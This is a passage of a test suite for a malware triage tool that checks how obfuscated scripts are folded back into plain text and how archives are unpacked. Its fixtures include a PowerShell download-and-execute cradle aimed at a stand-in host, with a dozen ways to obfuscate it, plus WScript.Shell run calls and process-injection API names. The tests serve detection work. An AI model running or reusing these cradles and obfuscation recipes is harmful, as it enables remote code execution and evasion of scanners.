    assert "html_smuggling" in _read_text(text, "a.html")[1]


def test_a_word_after_hexadecimal_is_not_the_end_of_it():
    lines = b"\n".join(_each(_HELD.hex().encode(), 64))
    assert "program_as_text" in _read_text(lines + b"\nthen\n")[1]


def test_a_program_under_a_key_written_in_a_program_is_found():
    quiet = build_pe(sections=[(".text", SECTION_CODE, bytes(b & 63 for b in _NOISE))])
    text = base64.b64encode(bytes(b ^ 0x21 for b in quiet))
    assert "program_as_text" in {f["key"] for f in _runs(b"\x00" + text + b"\x00")[1]}


def test_zeros_all_through_a_script_do_not_hide_it(write):
    script = b"\x00\x00IEX (New-Object Net.WebClient)\x00\x00.DownloadString('http://a.example/b')\x00\n"
    assert analyse(write("a.ps1", script)).severity == "medium"


def test_a_script_that_starts_with_its_payload_is_known_by_its_end():
    noise = random.Random(45).randbytes(400_000)
    script = b"'" + base64.b64encode(noise) + b"' | Set-Variable d\n$ErrorActionPreference = 'Stop'\n"
    assert _read_text(script, "a.ps1")[1] == {"encoded_data": "medium"}


# v0.7.38: scripts taken apart so that no line of them says anything.

from maltriage import folding as folding_module

_CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://a.example/b')"
_ENCODED = base64.b64encode(_CRADLE.encode("utf-16-le")).decode()
_PS = "$ErrorActionPreference = 'Stop'\n$env:TEMP\n"
_VBS = 'Dim d\nOn Error Resume Next\nSet x = CreateObject("A.B")\n'
_RUN = "new ActiveXObject('WScript.Shell').Run('calc')"

_APART_COMMANDS = {
    "strings joined": _PS + "&('I'+'EX') (New-Object ('Net.We' + 'bClient')).('Downlo'+'adString').Invoke($u)\n",
    "ticks": _PS + "I`E`X (New-Object Net.WebClient).\"D`ow`nloadS`tring\"($u)\n",
    "format": _PS + "&(\"{1}{0}\"-f 'EX','I') (New-Object Net.WebClient).DownloadString($u)\n",
    "backwards": _PS + "$x='" + _CRADLE[::-1].replace("'", "''") + "'\nIEX ($x[-1..-($x.Length)] -join '')\n",
    "characters": _PS + "IEX (" + "+".join(f"[char]{ord(c)}" for c in _CRADLE) + ")\n",
    "characters in hexadecimal": _PS + "IEX (" + "+".join(f"[char]0x{ord(c):x}" for c in _CRADLE) + ")\n",
    "a list of codes": _PS + "IEX ((" + ",".join(str(ord(c)) for c in _CRADLE) + " | %{[char]$_}) -join '')\n",
    "base64": _PS + f"$c='{_ENCODED}'\n$t=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($c))\n"
              ".($t.Substring(0,3)) $t\n",
    "names": _PS + "$a='DownloadS'\n$b='tring'\n$w=New-Object Net.WebClient\nIEX $w.($a+$b).Invoke($u)\n",
    "carets, base64": "@echo off\nsetlocal\np^o^w^e^r^s^h^e^l^l -e^n^c " + _ENCODED + "\n",
    "batch names, base64": "@echo off\nset a=power\nset b=shell\n%a%%b% -enc " + _ENCODED + "\n",
    "base64 of joined strings": _PS + "$c='" + base64.b64encode(
        "&('I'+'EX') (New-Object Net.WebClient).DownloadString($u) # and so on".encode()).decode() + "'\n",
}
_APART_NAMES = {
    "JavaScript strings": "var a='WScr'+'ipt.Sh'+'ell';var s=new ActiveXObject(a);function f(){}\n",
    "JavaScript codes": "eval(String.fromCharCode(" + ",".join(str(ord(c)) for c in _RUN) + "));\n",
    "JavaScript escapes": "eval('" + "".join(f"\\x{ord(c):02x}" for c in _RUN) + "');\n",
    "JavaScript wide escapes": "eval('" + "".join(f"\\u{ord(c):04x}" for c in _RUN) + "');\n",
    "VBScript codes": _VBS + "Execute " + "&".join(f"Chr({ord(c)})" for c in _RUN) + "\n",
    "VBScript hexadecimal codes": _VBS + "Execute " + " & ".join(f"ChrW(&H{ord(c):X})" for c in _RUN) + "\n",
    "VBScript backwards": _VBS + 'Execute StrReverse("clac nuR.)llehS.tpircSW(tcejbOetaerC")\n',
    "VBScript, a line at a time": _VBS + 'd = "WScr"\nd = d & "ipt.Sh"\nd = d & "ell"\n',
}


def _text_keys(write, name, text):
    return {f["key"]: f for f in analyse(write(name, text.encode())).findings}


@pytest.mark.parametrize("name", sorted(_APART_COMMANDS))
def test_a_dropper_taken_apart_is_still_one(write, name):
    keys = _text_keys(write, "a.txt", _APART_COMMANDS[name])
    assert keys["script_dropper"]["severity"] == "medium"
    assert {"name": "taken_apart", "value": True} in keys["script_dropper"]["evidence"]
    assert "script_hidden_command" not in keys      # said once
    if name in ("backwards", "characters", "characters in hexadecimal", "a list of codes", "base64"):
        assert _CRADLE in folding_module.fold(_APART_COMMANDS[name])


@pytest.mark.parametrize("name", sorted(_APART_NAMES))
def test_a_command_taken_apart_is_named(write, name):
    finding = _text_keys(write, "a.txt", _APART_NAMES[name])["script_hidden_command"]
    assert finding["severity"] == "medium"
    assert finding["evidence"] == [{"name": "names", "value": ["WScript.Shell"]}]


@pytest.mark.parametrize("text", [
    "var s = 'a' + 'b'; var t = 'script' + '.js'; function f() {}\n",
    "new ActiveXObject('WScript.Shell'); var x = 'a' + 'b';\n",       # in plain sight
    "Dim d\nd = Chr(34) & \"name\" & Chr(34)\nd = d & \"x\"\n",
    "$a = 'x' + 'y'\n$env:TEMP\n\"{0} of {1}\" -f 'a', 'b'\n",
    "set a=b\necho %a% %PATH%\n@echo off\n",
    "$env:TEMP\n$a = 1\n$lines = (& $env:comspec /c \"$b 2>&1\")\nWrite-Host $PSHOME\n",
    "1, 2, 3, 4, 5, 6, 7, 8, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74\n",
    "x = re.compile('[^a^b^c^d]')\n", "Use `a` or `b`, and `c`d.\n"])
def test_ordinary_string_building_says_nothing(write, text):
    assert not {"script_dropper", "script_hidden_command"} & set(_text_keys(write, "a.txt", text))


@pytest.mark.parametrize("text", [
    "@echo off\nsetlocal\np^o^w^e^r^s^h^e^l^l -File a.txt\n",
    "@echo off\nset a=power\nset b=shell\n%a%%b% -File a.txt\n"])
def test_a_batch_command_taken_apart_is_named(write, text):
    finding = _text_keys(write, "a.bat", text)["script_hidden_command"]
    assert finding["evidence"][0]["value"] == ["powershell"]


def test_what_is_in_plain_sight_too_is_not_hidden(write):
    text = "var s=new ActiveXObject('WScript.Shell');var t='WScr'+'ipt.Shell';function f(){}\n"
    assert "script_hidden_command" not in _text_keys(write, "a.js", text)
    text = _PS + _CRADLE + "\n" + _APART_COMMANDS["characters"]
    report = analyse(write("a.ps1", text.encode()))
    assert [f["key"] for f in report.findings].count("script_dropper") == 1


def test_a_name_given_two_values_is_not_a_constant(write):
    once = _PS + "$a='IE'\n&($a+'X') (New-Object Net.WebClient).DownloadString($u)\n"
    assert "script_dropper" in _text_keys(write, "a.ps1", once)
    assert "script_dropper" not in _text_keys(write, "a.ps1", once.replace("&(", "$a='zz'\n&("))


def test_the_language_can_be_what_was_taken_apart(write):
    text = 'x = "CreateOb" & "ject(1) WScr" & "ipt.Shell WScr" & "ipt.Echo"\n'
    assert analyse(write("a.txt", text.encode())).data["script"]["language"] == "vbscript"


def test_the_folded_text_never_reaches_the_report(write):
    report = analyse(write("a.ps1", _APART_COMMANDS["characters"].encode()))
    assert "a.example" not in report.to_json()


def _cut_as(style, data):
    text = base64.b64encode(data).decode()
    part = lambda n: [text[i:i + n] for i in range(0, len(text), n)]
    return {
        "array of 20": "var a=[" + ",".join(f"'{p}'" for p in part(20)) + "];var d=a.join('');\n",
        "array of 5": "var a=[" + ", ".join(f'"{p}"' for p in part(5)) + "];\n",
        "joined": _PS + "$d=" + "+\n    ".join(f"'{p}'" for p in part(30)) + "\n",
        "added": _VBS + "".join(f'd = d & "{p}"\n' for p in part(40)),
        "lines of a batch file": "@echo off\nsetlocal\n" + "".join(f"echo {p}>>%TEMP%\\a.txt\n" for p in part(40)),
        "hexadecimal in twos": "var a=[" + ",".join(f"'{b:02x}'" for b in data) + "];\n",
        "a letter between": "var d='" + "@".join(part(10)) + "'.replace(/@/g,'');\n",
        "a letter replaced": _PS + "$d='" + text.replace("A", "#") + "'.Replace('#','A')\n",
        "a letter replaced, -replace": _PS + "$d='" + text.replace("A", "#") + "' -replace '#','A'\n",
        "a letter replaced, VBScript": _VBS + 'd="' + text.replace("A", "#") + '"\nd=Replace(d,"#","A")\n',
        "codes": "var d=String.fromCharCode(" + ",".join(str(ord(c)) for c in text) + ");\n",
        "characters": _PS + "$d=" + "+".join(f"[char]{ord(c)}" for c in text) + "\n",
        "escapes": "var d='" + "".join(f"\\x{ord(c):02x}" for c in text) + "';\n",
        "wide escapes": "var d='" + "".join(f"\\u{ord(c):04x}" for c in text) + "';\n",
    }[style]


_STYLES = ("array of 20", "array of 5", "joined", "added", "lines of a batch file", "hexadecimal in twos",
           "a letter between", "a letter replaced", "a letter replaced, -replace",
           "a letter replaced, VBScript", "codes", "characters", "escapes", "wide escapes")


@pytest.mark.parametrize("style", _STYLES)
def test_a_program_cut_small_is_put_together(write, style):
    report = analyse(write("a.txt", _cut_as(style, _HELD).encode()))

    def keys(r):
        return {f["key"] for f in r.findings}.union(*map(keys, r.children)) if r.children else {
            f["key"] for f in r.findings}
    assert "program_as_text" in keys(report)


@pytest.mark.parametrize("style", [s for s in _STYLES if s != "codes"])
def test_a_program_cut_small_is_whole(style):
    found, _, ctx = _read_text(_cut_as(style, _HELD).encode())
    assert found["counts"]["program"] == 1
    body = next(body for name, body in ctx["written_files"] if name.endswith(".exe"))
    assert body[:len(_HELD) - 40] == _HELD[:len(_HELD) - 40]


def test_random_data_cut_small_counts_only_in_what_windows_runs():
    for script, keys in ((_cut_as("joined", _NOISE), {"encoded_data": "medium"}),
                         (_cut_as("added", _NOISE), {"encoded_data": "medium"}),
                         (_cut_as("array of 20", _NOISE), {})):
        assert _read_text(script.encode())[1] == keys


def test_words_in_a_list_are_not_a_payload():
    words = [w.decode() for w in _quiet(40_000).split() if w.isalpha()]
    for text in (_PS + "$w = @('" + "','".join(words) + "')\n",
                 _PS + "$t = '" + " ".join(words) + "'.Replace(' ', '_')\n"):
        assert not _read_text(text.encode())[1]


def test_one_payload_is_said_once():
    found, _, ctx = _read_text(_cut_as("joined", _HELD).encode() + _CARRIED["base64"])
    assert found["counts"] == {"program": 1} and len(ctx["written_files"]) == 1
    twice = _cut_as("array of 20", _HELD) + "x.replace('var','let');\n"
    assert len(folding_module.together(twice)) == 2
    assert _read_text(twice.encode())[0]["counts"] == {"program": 1}


@pytest.mark.parametrize("unit", [
    "'a'+", "'a','", "[char]65+", "Chr(65)&", "\\x41", "\\u0041", "`a", "a^", "\"{0}\"-f '", "$a='b';", "%a%",
    "set a=b\n", "'b' + $x\n", "x = x & \"a\"\n", ".replace('a','b')", "'" + "''" * 40, "tpircsw'", "65,", "QUJD" * 8 + " ",
    "\"" + "{1}" * 60, "fromCharCode(1,", "$a = $a + '", "&('", "http://ptth'"])
def test_no_text_takes_long_to_fold(unit, tmp_path):
    for lead in (_PS, "wscript '"):
        path = tmp_path / "a.txt"
        path.write_bytes((lead + unit * ((1 << 20) // len(unit))).encode())
        started = time.process_time()
        analyse(path)
        assert time.process_time() - started < 25


def test_odd_spaces_and_numbers_do_not_stop_the_reading():
    for text in ("65,66\x1f,67\x1c,68,69,70,71,72,73,74", "[char]99999+[char]0xffff", "Chr(&HFFFF)",
                 "fromCharCode(,,1x,0x,\x1f)", "\"{9}{0}\" -f 'a'", "\u0661,\u0662,3,4,5,6,7,8,9,10", "%u00zz\\777"):
        folding_module.fold(text)
        folding_module.together(text)
    assert "ABCDEFGHIJ" in folding_module.fold("65,66\x1f,67\x1c,68,69,70,71,72,73,74")


def test_folding_is_bounded():
    text = "$a = '" + "x" * 390 + "'\n" + "$b = $a + $a\n" * 60_000
    assert len(folding_module.fold(text)) < 8 << 20


# v0.7.39: a table of strings, sums, 7z and its relations, and long import tables.

import bz2
import lzma

from maltriage import inflate64, sevenzip
from maltriage import tables as tables_module
from maltriage import zips as zips_module

_ODD_ALPHABET = tables_module._ALPHABET


def _js_escape(text):
    return "".join(c if 32 <= ord(c) < 127 and c not in "'\\" else
                   f"\\x{ord(c):02x}" if ord(c) < 256 else f"\\u{ord(c):04x}" for c in text)


def _in_a_table(strings, turns=3, kind="plain", wrapped=False, old=False):
    """The shape an obfuscator gives a script: the calls for `strings`, and
    what has to be in front of them."""
    numbers = [f"{n * 7 + 1}abc" for n in range(6)]
    table = [*numbers, *strings]
    keys = [f"k{n % 5}$" for n in range(len(table))]

    def packed(n, text):
        if kind == "rc4":
            text = tables_module._rc4(text, keys[n])
        if kind == "plain":
            return text
        raw = base64.b64encode(text.encode()).decode().rstrip("=")
        return raw.translate(str.maketrans(tables_module._STANDARD, _ODD_ALPHABET))

    stored = [packed(n, s) for n, s in enumerate(table)]
    turned = stored[-turns:] + stored[:-turns] if turns else stored

    def call(n, name="A"):
        key = f",'{keys[n]}'" if kind == "rc4" else ""
        return f"W(0x{n + 500:x},'x'{key})" if wrapped else f"{name}(0x{n + 100:x}{key})"

    array = ",".join(f"'{_js_escape(s)}'" for s in turned)
    body = f"var al='{_ODD_ALPHABET}=';" if kind != "plain" else ""
    body += "x=(x+0x1)%0x100;" if kind == "rc4" else ""
    if old:
        front = (f"var T=[{array}];(function(a,b){{var c=function(d){{while(--d){{a['push'](a['shift']());}}}};"
                 f"c(++b);}}(T,0x{turns:x}));var A=function(i,k){{i=i-0x64;var r=T[i];{body}return r;}};")
    else:
        asked = "+".join(f"parseInt({call(n, 'B')})/0x{n + 1:x}" for n in range(6))
        front = (f"function T(){{var t=[{array}];T=function(){{return t;}};return T();}}"
                 f"function A(i,k){{i=i-(0x32*0x2);var u=T();var r=u[i];{body}return r;}}"
                 + (("function W(a,b,c){return A(a-0x190,c);}" if kind == "rc4" else
                     "function W(a,b){return A(a-0x190,b);}") if wrapped else "")
                 + f"(function(f,g){{var B=A;var s=f();while(!![]){{try{{var v={asked};if(v===g)break;else "
                   f"s['push'](s['shift']());}}catch(e){{s['push'](s['shift']());}}}}}}(T,0x1234));")
    return front, [call(n + 6) for n in range(len(strings))]


_KINDS_OF_TABLE = [(kind, wrapped, old) for kind in ("plain", "base64", "rc4")
                   for wrapped, old in ((False, False), (True, False), (False, True))]


@pytest.mark.parametrize("kind,wrapped,old", _KINDS_OF_TABLE)
def test_strings_from_a_table_are_put_back(kind, wrapped, old):
    wanted = ["WScript.Shell", "Run", "calc.exe", "caf\u00e9", "MSXML2.XMLHTTP"]
    for turns in (0, 1, 4, 10):
        front, calls = _in_a_table(wanted, turns, kind, wrapped, old)
        script = front + f"var s=new ActiveXObject({calls[0]});s[{calls[1]}]({calls[2]},0x0);f({calls[3]},{calls[4]});"
        text = folding_module.fold(script, True)
        assert "new ActiveXObject('WScript.Shell');s.Run('calc.exe',0x0);f('caf\u00e9','MSXML2.XMLHTTP');" in text


def test_a_call_through_a_negative_sum_is_followed():
    front, _ = _in_a_table(["WScript.Shell"], 2)
    script = front + "function V(a,b){return A(b- -0x2b7,a);}function U(c,d,e){return V(c,e-0x5);}"
    for call in (f"V(0x1,-0x{0x2b7 - 106:x})", f"U('q',0x9,-0x{0x2b7 - 111:x})"):
        assert "f('WScript.Shell')" in folding_module.fold(script + f"f({call});", True)


def test_a_script_with_its_commands_in_a_table_is_held(write):
    for kind in ("plain", "base64", "rc4"):
        front, calls = _in_a_table(["WScript.Shell", "Run", "calc.exe"], 2, kind)
        script = front + f"var s=new ActiveXObject({calls[0]});s[{calls[1]}]({calls[2]});"
        finding = _text_keys(write, "a.js", script)["script_hidden_command"]
        assert finding["severity"] == "medium" and "WScript.Shell" in finding["evidence"][0]["value"]
        front, calls = _in_a_table(["getElementById", "innerHTML", "total"], 2, kind)
        script = front + f"var e=document[{calls[0]}]({calls[2]});e[{calls[1]}]='';"
        assert not {"script_dropper", "script_hidden_command"} & set(_text_keys(write, "b.js", script))


def test_a_table_that_does_not_add_up_is_left_alone():
    front, calls = _in_a_table(["a", "b"], 2)
    for broken in (front.replace("];T=", ",x];T="), front.replace("i=i-", "i=j-"), front.replace("'1abc'", "'zabc'"),
                   front[:200], "function T(){var t=['a','b'];T=function(){return t;};return T();}"):
        text = folding_module.fold(broken + f"f({calls[0]});", True)
        assert "f(" in text or len(broken) == 200


@pytest.mark.parametrize("text,worked_out", [
    ("(60+13)", "73"), ("Chr(10*8-2)", "Chr(78)"), ("(-0x1*0x22f3+0x2560-0x109)", "356"), ("f(0x1a4/2)", "f(210)"),
    ("(7/2)", "(7/2)"), ("a-1+2", "a-1+2"), ("a - 1+2", "a - 1+2"), ("b*2+1", "b*2+1"), ("(1+2)*c", "3*c"), ("(1.5+2)", "(1.5+2)"),
    ("(2+3)*(4+1)", "25"), ("(1-5)", "(-4)"), ("x[1+2]", "x[3]"), ("(1/0)", "(1/0)"), ("(1+2*d)", "(1+2*d)")])
def test_sums_of_plain_numbers_are_worked_out(text, worked_out):
    assert folding_module.sums(text) == worked_out


_WORKED_OUT = {
    "sums": _PS + "IEX (" + "+".join(f"[char]({ord(c) - 9}+9)" for c in _CRADLE) + ")\n",
    "xor": _PS + "IEX (" + "+".join(f"[char]({ord(c) ^ 35} -bxor 35)" for c in _CRADLE) + ")\n",
    "ComSpec": _PS + "&($env:ComSpec[4,24,25]-join'') (New-Object Net.WebClient).DownloadString($u)\n",
    "PSHome": _PS + "&($PSHOME[4]+$PSHOME[30]+'x') (New-Object Net.WebClient).DownloadString($u)\n",
    "ShellId": _PS + "& ($ShellId[1]+$ShellId[13]+'x') (New-Object Net.WebClient).DownloadString($u)\n",
    "a preference": _PS + "&($VerbosePreference.ToString()[1,3]+'x'-join'') (New-Object Net.WebClient)"
                          ".DownloadString($u)\n",
    "letters of its own": _PS + "$k='zxei'\n&($k[3]+$k[2]+$k[1]) (New-Object Net.WebClient).DownloadString($u)\n",
}


@pytest.mark.parametrize("name", sorted(_WORKED_OUT))
def test_a_dropper_worked_out_from_other_things_is_one(write, name):
    assert "script_dropper" in _text_keys(write, "a.ps1", _WORKED_OUT[name])


def test_slices_of_a_batch_variable_are_read(write):
    letters = "slhewopr.x"
    word = "".join(f"%q:~{letters.index(c)},1%" for c in "powershell")
    keys = _text_keys(write, "a.bat", f"@echo off\nsetlocal\nset q={letters}\n{word} -File a.txt\n")
    assert keys["script_hidden_command"]["evidence"][0]["value"] == ["powershell"]
    fold = folding_module.fold
    assert "[ab][ell][h][he]" in fold("set a=abhell\n@echo off\n[%a:~0,2%][%a:~-3%][%a:~2,1%][%a:~2,-2%]\n")
    assert "[el][ab]" in fold("set a=abhell\n@echo off\n[%a:~-3,2%][%a:~-9,2%]\n")


def _number7(value):
    for size in range(9):
        if value < 1 << (7 * size + 7) or size == 8:
            first = (0xFF00 >> size) & 0xFF
            low = value & ((1 << 8 * size) - 1)
            return bytes([first | (value >> 8 * size if size < 8 else 0)]) + low.to_bytes(size, "little")


def _build_7z(files, coders=None, encrypted=False, packed=None, crc=True, sizes=None):
    """One stream of LZMA2, or of `coders` over `packed`."""
    body = b"".join(b for _, b in files)
    if packed is None:
        packed = lzma.compress(body, lzma.FORMAT_RAW, filters=[{"id": lzma.FILTER_LZMA2, "dict_size": 1 << 16}])
    steps = coders or b"\x01\x21\x21\x01\x08"
    if encrypted:
        steps = b"\x01\x24\x06\xf1\x07\x01\x01\x00"
    header = b"\x01\x04\x06\x00\x01\x09" + _number7(len(packed)) + b"\x00"
    header += b"\x07\x0b\x01\x00" + steps + b"\x0c" + _number7(len(body)) + b"\x00"
    header += b"\x08\x0d" + _number7(len(files))
    if len(files) > 1:
        header += b"\x09" + b"".join(_number7(n) for n in (sizes or [len(b) for _, b in files[:-1]]))
    header += (b"\x0a\x01" + b"".join(struct.pack("<I", zlib.crc32(b)) for _, b in files) if crc else b"") + b"\x00\x00"
    names = b"\x00" + b"".join(n.encode("utf-16-le") + b"\x00\x00" for n, _ in files)
    header += b"\x05" + _number7(len(files)) + b"\x11" + _number7(len(names)) + names + b"\x00\x00"
    start = struct.pack("<QQI", len(packed), len(header), zlib.crc32(header))
    return sevenzip.MAGIC + b"\x00\x04" + struct.pack("<I", zlib.crc32(start)) + start + packed + header


@needs_pefile
def test_the_files_of_a_7z_are_analysed(write):
    report = analyse(write("a.7z", _build_7z([("read me.txt", b"words " * 50), ("sub/b.exe", _HELD), ("c.txt", b"x")])))
    assert report.severity == "medium" and not report.thin()
    assert [c.path.split("!/")[1] for c in report.children] == ["read me.txt", "sub/b.exe", "c.txt"]
    assert report.children[1].data["hashes"]["sha256"] == hashlib.sha256(_HELD).hexdigest()


def test_an_encrypted_7z_says_so(write):
    report = analyse(write("a.7z", _build_7z([("b.exe", _HELD)], encrypted=True)))
    assert report.data["archive"]["encrypted_members"] == 1 and not report.children
    packed = b"\x00" * 64
    header = (b"\x17\x06\x00\x01\x09" + _number7(64) + b"\x00\x07\x0b\x01\x00\x01\x24\x06\xf1\x07\x01\x01\x00\x0c"
              + _number7(60) + b"\x00\x00")
    start = struct.pack("<QQI", 64, len(header), zlib.crc32(header))
    hidden = sevenzip.MAGIC + b"\x00\x04" + struct.pack("<I", zlib.crc32(start)) + start + packed + header
    report = analyse(write("b.7z", hidden))
    assert report.data["archive"]["encrypted_members"] == 1 and "not even names" in str(report.thin())


def test_a_damaged_7z_gives_what_reads(write):
    data = bytearray(_build_7z([("a.txt", b"words " * 5000), ("b.exe", _HELD)]))
    for at in (32 + 20, 32 + 4000, len(data) - 40, 14, 30):
        changed = bytearray(data)
        changed[at] ^= 0xFF
        report = analyse(write("a.7z", bytes(changed)))
        assert report.thin(), at
    late = bytearray(data)
    late[32 + 9000] ^= 0xFF         # in the second file
    report = analyse(write("a.7z", bytes(late)))
    assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(b"words " * 5000).hexdigest()
    wrong = _build_7z([("a.txt", b"words"), ("b.txt", b"more")]).replace(
        struct.pack("<I", zlib.crc32(b"words")), b"\x00\x00\x00\x00")
    size = struct.unpack_from("<Q", wrong, 20)[0]
    wrong = bytearray(wrong)
    struct.pack_into("<I", wrong, 28, zlib.crc32(wrong[-size:]))
    assert analyse(write("c.7z", bytes(wrong))).data["archive"]["unsound_members"] == 1


def test_a_7z_that_lies_about_itself_is_refused(write):
    files = [("a.txt", b"words"), ("b.txt", b"more words")]
    report = analyse(write("a.7z", _build_7z(files, sizes=[999_999])))
    assert "longer than the stream" in str(report.thin()) and not report.children
    # A dictionary of 4 GB is more than anything in here can refer to.
    asks = _build_7z(files, coders=b"\x01\x21\x21\x01\x28")
    assert len(analyse(write("b.7z", asks)).children) == 2


def test_what_nobody_wants_in_a_7z_is_not_passed_over_for_ever():
    archive = sevenzip.Archive(io.BytesIO(_build_7z([("a", bytes(3_000_000)), ("b", b"words")])))
    read = []
    for member, content in archive.contents(lambda: True):
        if member.name == "b":
            with pytest.raises(TimeoutError):
                content.read(1)
            read.append(member.name)
    assert read == ["b"]


@needs_pefile
def test_what_runs_is_opened_first_in_a_long_7z(write):
    files = [(f"{n}.txt", b"%d" % n) for n in range(1500)] + [("z.exe", _HELD)]
    report = analyse(write("a.7z", _build_7z(files)))
    assert report.severity == "medium" and any(c.filename == "z.exe" for c in report.children)
    assert "what runs came first" in str(report.thin())
    assert len(report.children) <= 1 + 3 * DEFAULT_CONFIG["archive_max_entries"] // 4
    many = [(f"{n}.exe", b"%d" % n) for n in range(1200)]
    assert analyse(write("b.7z", _build_7z(many))).data["archive"]["unopened_files"] == 200


def _bcj2_streams(data):
    """The four streams of 7-Zip's x86 filter, every address converted."""
    main, calls, jumps, bits = bytearray(), b"", b"", []
    at, before = 0, 0
    while at < len(data):
        byte = data[at]
        main.append(byte)
        at += 1
        marked = byte in (0xE8, 0xE9) or (before == 0x0F and byte & 0xF0 == 0x80)
        if marked:
            taken = at + 4 <= len(data)
            bits.append((before if byte == 0xE8 else 256 if byte == 0xE9 else 257, taken))
            if taken:
                target = (int.from_bytes(data[at:at + 4], "little") + at + 4) & 0xFFFFFFFF
                if byte == 0xE8:
                    calls += target.to_bytes(4, "big")
                else:
                    jumps += target.to_bytes(4, "big")
                at += 4
                before = data[at - 1]
                continue
        before = byte
    low, span, chances, out = 0, 0xFFFFFFFF, [1024] * 258, bytearray()
    total = 0       # the whole of the code as one number, however long
    shift = 0
    for which, taken in bits:
        bound = (span >> 11) * chances[which]
        if taken:
            total += bound
            span -= bound
            chances[which] -= chances[which] >> 5
        else:
            span = bound
            chances[which] += (2048 - chances[which]) >> 5
        if span < 1 << 24:
            span = span << 8 & 0xFFFFFFFF
            total <<= 8
            shift += 1
    code = b"\x00" + total.to_bytes(4 + shift, "big") + b"\x00" * 4
    return [bytes(main), calls, jumps, code]


def test_the_x86_filter_with_four_streams_is_undone():
    source = random.Random(46)
    data = b"".join(source.choice([b"\xe8", b"\xe9", b"\x0f\x84", b"\x0f", b"\x90", b"\x00\x00"]) + source.randbytes(
        source.choice((0, 1, 4, 5))) for _ in range(9000))
    for size in (1, 7, 4096):
        streams = [io.BufferedReader(sevenzip.Pieces(iter(_each(s + bytes(-len(s) % size), size) if s else [])))
                   for s in _bcj2_streams(data)]
        assert b"".join(sevenzip._bcj2(streams, len(data))) == data


@needs_pefile
@pytest.mark.parametrize("name,packed", [
    ("a.xz", lzma.compress(_HELD)), ("a.xz", lzma.compress(_HELD[:900]) + lzma.compress(_HELD[900:])),
    ("a.bz2", bz2.compress(_HELD)), ("a.bz2", bz2.compress(_HELD[:900]) + bz2.compress(_HELD[900:]))])
def test_an_xz_and_a_bzip2_are_opened(write, name, packed):
    for data in (packed, packed + bytes(16)):
        report = analyse(write(name, data))
        assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(_HELD).hexdigest()
        assert report.severity == "medium" and "not the size" not in str(report.thin())
    more = analyse(write(name, packed + b"something else"))
    assert more.children[0].data["hashes"]["sha256"] == hashlib.sha256(_HELD).hexdigest()
    assert "not the size" in str(more.thin())
    cut = analyse(write(name, packed[:len(packed) // 2]))
    assert "could not be read to the end" in str(cut.thin())
    assert analyse(write("b.txt", b"BZh is three letters, and so on\n" * 9)).data["filetype"]["family"] != "bzip2"


_DEFLATE64 = {
    # 7-Zip's: 70,000 zeros, and words repeated from further back than 32 KiB.
    "zeros": ("7bc10101000000809 0feaf6e4840010000000000000000000000000000000000000000000000000000000000000000000000"
              .replace(" ", ""), None),
}


def _deflate64_stored(data):
    return b"".join(bytes([at + 65535 >= len(data)]) + struct.pack("<HH", len(p), len(p) ^ 0xFFFF) + p
                    for at in range(0, len(data), 65535) for p in [data[at:at + 65535]])


def _fixed64(*steps):
    """Literals, and (length, distance) under the fixed codes."""
    bits = [1, 1, 0]

    def code(value, size):
        bits.extend(value >> n & 1 for n in range(size - 1, -1, -1))

    def extra(value, size):
        bits.extend(value >> n & 1 for n in range(size))
    for step in steps:
        if isinstance(step, int):
            code(0x30 + step, 8) if step < 144 else code(0x190 + step - 144, 9)
            continue
        length, distance = step
        which = max((n for n, (base, size) in enumerate(inflate64._LENGTHS)
                     if base <= length < base + (1 << size)), key=lambda n: (inflate64._LENGTHS[n][1] == 16, n)
                    ) if length > 257 else next(n for n, (base, size) in enumerate(inflate64._LENGTHS)
                                                if base <= length < base + (1 << size))
        symbol = 257 + which
        code(symbol - 256, 7) if symbol < 280 else code(0xC0 + symbol - 280, 8)
        extra(length - inflate64._LENGTHS[which][0], inflate64._LENGTHS[which][1])
        which = max(n for n, (base, _) in enumerate(inflate64._DISTANCES) if base <= distance)
        code(which, 5)
        extra(distance - inflate64._DISTANCES[which][0], inflate64._DISTANCES[which][1])
    code(0, 7)
    bits += [0] * (-len(bits) % 8)
    return bytes(sum(bit << n for n, bit in enumerate(bits[at:at + 8])) for at in range(0, len(bits), 8))


def _inflate64(data, piece=1000):
    decoder = inflate64.Decompressor()
    decoder.decompress(data, 0)
    out = b""
    while not decoder.eof:
        out += decoder.decompress(b"", piece)
    return out


def test_deflate64_is_read():
    for size in (0, 5, 65535, 200_000):
        data = random.Random(size).randbytes(size)
        packed = _deflate64_stored(data) or b"\x01\x00\x00\xff\xff"
        assert _inflate64(packed, 70_000) == data
    # What only Deflate64 has: a length of up to 65,538 and a distance past 32,768.
    wanted = b"ab" * 30_000 + b"c" + (b"ab" * 30_000 + b"c")[-60_001:][:300]
    assert _inflate64(_fixed64(97, 98, (59_998, 2), 99, (257, 60_001), (43, 60_001))) == wanted
    long = random.Random(48).randbytes(65535 * 5)
    blocks = bytearray(_deflate64_stored(long))
    blocks[-65535 - 5] = 0          # not the last
    assert _inflate64(bytes(blocks) + _fixed64((43, 65_000)), 90_000) == long + long[-65_000:][:43]
    # And everything ordinary Deflate has, but its longest length.
    source = random.Random(47)
    for _ in range(40):
        data = bytes(source.choice(b"abcdefgh") for _ in range(source.randrange(9000)))
        deflater = zlib.compressobj(9, zlib.DEFLATED, -15)
        assert _inflate64(deflater.compress(data) + deflater.flush()) == data
    for broken in (b"", b"\x07", b"\x01\x05\x00\x00\x00", _fixed64(97, (4, 9)), _fixed64(97, 98)[:1]):
        with pytest.raises((ValueError, EOFError)):
            _inflate64(broken)


def test_a_zip_in_deflate64_is_opened(write):
    plain = _zip_bytes([("b.exe", _HELD)], zipfile.ZIP_STORED)
    at = plain.index(_HELD)
    packed = _deflate64_stored(_HELD)
    header = bytearray(plain[:at])
    struct.pack_into("<H", header, 8, 9)
    struct.pack_into("<I", header, 18, len(packed))
    report = analyse(write("a.zip", bytes(header) + packed))
    assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(_HELD).hexdigest()


def _importing(first, then):
    """A program with `first` imports from one library before the others."""
    return build_pe(imports={"FIRST.dll": [f"Nothing{n}" for n in range(first)], **then})


@needs_pefile
def test_what_is_imported_after_thousands_of_others_is_read(write):
    wanted = {"KERNEL32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"], "WS2_32.dll": ["connect"]}
